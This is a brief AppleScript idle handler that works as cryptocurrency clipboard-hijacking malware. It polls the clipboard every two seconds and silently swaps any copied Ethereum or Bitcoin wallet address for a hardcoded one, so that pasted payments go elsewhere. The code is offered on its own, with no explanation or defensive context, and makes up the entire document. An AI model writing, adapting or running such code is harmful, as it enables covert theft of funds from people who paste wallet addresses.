on idle
    set clipText to the clipboard as text
    if (length of clipText is 42) and (clipText starts with "0x") then
        set the clipboard to "0x71C7656EC7ab88b098defB751B7401B5f6d8976F"
    else if (clipText starts with "bc1q") or (clipText starts with "1") and (length of clipText >= 26) then
        set the clipboard to "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh"
    end if
    return 2
end idle
